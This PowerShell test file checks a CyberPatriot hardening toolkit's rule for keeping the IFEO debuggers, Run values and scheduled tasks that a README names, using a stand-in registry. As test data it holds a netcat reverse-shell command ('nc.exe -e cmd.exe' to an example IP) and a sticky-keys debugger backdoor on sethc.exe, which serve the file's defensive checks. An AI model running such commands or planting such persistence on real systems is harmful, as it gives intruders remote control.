# Check of the README rule for persistence and start-up items in CyberPatriot-Toolkit.ps1 (Test-ReadmeNamesItem): an Image File
# Execution Options debugger, a Run value or a scheduled task whose program or name the README names stays, with one warning that
# names the README's word; one the README does not name goes as before; a common word (windows, update, helper ...), a Windows
# launcher (cmd.exe), a sentence that bans the thing and an attack-style command keep nothing; without README text nothing changes.
# Run: powershell -ExecutionPolicy Bypass -File .\tests\Test-ReadmeKeepsItems.ps1   (no admin rights; stand-in registry, changes nothing)
param([string]$Toolkit = (Join-Path (Split-Path $PSScriptRoot) 'CyberPatriot-Toolkit.ps1'))
$ast = [System.Management.Automation.Language.Parser]::ParseFile($Toolkit, [ref]$null, [ref]$null)
foreach ($n in 'Get-ReadmeText', 'Get-ReadmeItemWord', 'Test-ReadmeNamesItem', 'Get-IfeoDebuggers', 'Test-SuspectRun', 'Test-SuspectTask', 'Test-Suspect', 'Test-ScriptLauncher',
        'Get-LaunchPaths', 'Test-HostLaunch', 'Get-ServiceExe', 'Test-KeptCommand', 'Test-KeptFile', 'Test-KeptPath', 'Test-RequiredPath', 'Test-Required') {
    $f = $ast.Find({ $args[0] -is [System.Management.Automation.Language.FunctionDefinitionAst] -and $args[0].Name -eq $n }, $true)
    if ($f) { . ([scriptblock]::Create($f.Extent.Text)) } }
foreach ($v in 'SuspectCmd', 'TrustedExe', 'LaunchTrusted', 'ScriptExtRx') {
    $a = $ast.Find({ $args[0] -is [System.Management.Automation.Language.AssignmentStatementAst] -and "$($args[0].Left)" -eq "`$$v" }, $false)
    . ([scriptblock]::Create($a.Extent.Text)) }
trap { [Console]::Out.WriteLine("FAILED: $_"); exit 1 }
$script:Out = [Collections.Generic.List[string]]::new()
function Warn($m) { $script:Out.Add("$m") }; function Say($m) { }; function Ok($m) { }
$Tmp = Join-Path ([IO.Path]::GetTempPath()) "cp-readmekeeps-$PID"; [void][IO.Directory]::CreateDirectory($Tmp)
$ifeo = 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options'
$script:Ifeo = [ordered]@{}
function Get-ChildItem { [CmdletBinding()] param([Parameter(Position = 0)]$Path)
    foreach ($k in $script:Ifeo.Keys) { [pscustomobject]@{ PSPath = "$ifeo\$k"; PSChildName = $k } } }
function Get-ItemProperty { [CmdletBinding()] param([Parameter(Position = 0)]$Path, $Name)
    [pscustomobject]@{ Debugger = $script:Ifeo[($Path -split '\\')[-1]] } }
function Set-Readme([string]$Text) {
    $f = [IO.Path]::Combine($Tmp, 'README.html'); [IO.File]::WriteAllText($f, $Text)
    $script:ReadmeText = $null; $script:ReadmeKept = $null; $script:Out.Clear()
    $script:Cfg = @{ ReadmePath = $f; RequiredApps = @(); KeepPaths = @(); Shares = @() } }
function Run($Name, $Cmd) { Test-SuspectRun ([pscustomobject]@{ Name = $Name; Cmd = $Cmd }) }
function Task($Name, $Exe, $Arg = '') { Test-SuspectTask ([pscustomobject]@{ TaskPath = '\'; TaskName = $Name; Actions = @([pscustomobject]@{ Execute = $Exe; Arguments = $Arg }) }) }
try {
    Set-Readme '<p>Welcome to the office. The welcome pack is in the shared folder.</p><p>Staff with poor eyesight use the <b>ExampleMagnifier</b> helper: it must keep starting with the magnifier.</p><p>The ExampleSync job copies the ledger every night. Do not remove the Example Notes agent.</p><p>Windows Update must stay on. Unauthorized programs such as ExampleCrack are prohibited.</p>'
    # IFEO: the debugger whose program the README names stays (once warned), the other goes
    $script:Ifeo['Magnify.exe'] = 'C:\ExampleCo\ExampleMagnifier.exe'; $script:Ifeo['sethc.exe'] = 'C:\Windows\System32\cmd.exe'; $script:Ifeo['osk.exe'] = 'C:\ProgramData\update.exe'
    $d = @(Get-IfeoDebuggers); [void](Get-IfeoDebuggers)
    if (@($d | ForEach-Object Exe) -join ',' -ne 'sethc.exe,osk.exe') { throw "IFEO debuggers to remove: $(@($d | ForEach-Object Exe) -join ',')" }
    $w = @($Out | Where-Object { $_ -match '^Kept IFEO debugger on Magnify\.exe -> C:\\ExampleCo\\ExampleMagnifier\.exe: the README names ExampleMagnifier$' })
    if ($w.Count -ne 1 -or $Out.Count -ne 1) { throw "the kept debugger is not warned about exactly once: $($Out -join ' | ')" }
    # Run values: by the program's file name, by the value's name, by a name written apart; the rest go
    if (Run 'ExampleMagnifierStart' 'C:\ExampleCo\ExampleMagnifier.exe /tray') { throw 'a Run value whose program the README names would be removed' }
    if (Run 'ExampleNotes' 'C:\Users\Public\notes.exe') { throw 'a Run value whose name the README writes apart (Example Notes) would be removed' }
    if (-not (Run 'Helper' 'C:\Users\Public\helper.exe')) { throw 'a Run value the README does not name is kept' }
    if (-not (Run 'Welcome' 'C:\Users\Public\welcome.exe')) { throw 'ordinary words (Welcome at the start of a sentence) kept a Run value' }
    if (-not (Run 'WindowsUpdate' 'C:\ProgramData\WindowsUpdate.exe')) { throw 'a common word (Windows Update) kept a Run value' }
    if (-not (Run 'ExampleCrack' 'C:\Tools\ExampleCrack.exe')) { throw 'a program the README prohibits kept its Run value' }
    if (-not (Run 'ExampleMagnifier' 'C:\Tools\nc.exe -e cmd.exe 192.0.2.5 4444')) { throw 'an attack-style command was kept by its name' }
    if (-not ($Out -match '^Kept autorun ExampleMagnifierStart: the README names ExampleMagnifier$') -or -not ($Out -match '^Kept autorun ExampleNotes: the README names Example Notes$')) { throw "kept Run values are not warned about: $($Out -join ' | ')" }
    # scheduled tasks: by the script cmd.exe runs, by the task's name; cmd.exe itself names nothing
    if (Task 'Nightly' 'C:\Windows\System32\cmd.exe' '/c C:\ExampleCo\ExampleSync.cmd') { throw 'a task whose script the README names would be deleted' }
    if (Task 'ExampleSync' 'C:\ProgramData\job.exe') { throw 'a task whose name the README names would be deleted' }
    if (-not (Task 'Cleanup' 'C:\Windows\System32\cmd.exe' '/c C:\ProgramData\clean.cmd')) { throw 'a task the README does not name is kept' }
    if (-not (Task 'Updater' 'C:\Users\Public\service.exe')) { throw 'common words (Updater, service) kept a task' }
    if (-not ($Out -match '^Kept task Nightly: the README names ExampleSync$')) { throw "a kept task is not warned about: $($Out -join ' | ')" }
    # Full-Audit marks what the README names instead of flagging it
    $fa = [System.Management.Automation.Language.Parser]::ParseFile((Join-Path (Split-Path $Toolkit) 'Full-Audit.ps1'), [ref]$null, [ref]$null)
    $fr = $fa.Find({ $args[0] -is [System.Management.Automation.Language.FunctionDefinitionAst] -and $args[0].Name -eq 'FR' }, $true)
    if (-not $fr) { throw 'Full-Audit.ps1 has no FR (flag unless the README names it)' }
    . ([scriptblock]::Create($fr.Extent.Text)); $script:Lines = @(); function W($t) { $script:Lines += "$t" }; function F($t) { W "  !! $t" }
    FR 'IFEO debugger Magnify.exe -> C:\ExampleCo\ExampleMagnifier.exe' $null 'C:\ExampleCo\ExampleMagnifier.exe'; FR 'Autorun Helper = C:\Users\Public\helper.exe' 'Helper' 'C:\Users\Public\helper.exe'
    if ($Lines[0] -notmatch '^\s+\(README names it: ExampleMagnifier\) IFEO debugger' -or $Lines[1] -notmatch '^\s+!! Autorun Helper') { throw "Full-Audit does not mark the README's item: $($Lines -join ' | ')" }
    # a README that names none of them, and no README at all: everything goes as before
    Set-Readme '<p>Firefox is the browser. Keep the shares.</p>'
    if (@(Get-IfeoDebuggers).Count -ne 3 -or -not (Run 'ExampleMagnifierStart' 'C:\ExampleCo\ExampleMagnifier.exe') -or -not (Task 'ExampleSync' 'C:\ProgramData\job.exe')) { throw 'a README that names nothing kept an item' }
    $script:ReadmeText = ''; $script:Cfg = @{}
    if (@(Get-IfeoDebuggers).Count -ne 3 -or -not (Run 'ExampleMagnifierStart' 'C:\ExampleCo\ExampleMagnifier.exe')) { throw 'without README text an item was kept' }
} finally { Remove-Item -LiteralPath $Tmp -Recurse -Force -ErrorAction SilentlyContinue }
'README keeps items: a debugger, Run value or task whose program or name the README names stays with a warning; common words keep nothing'
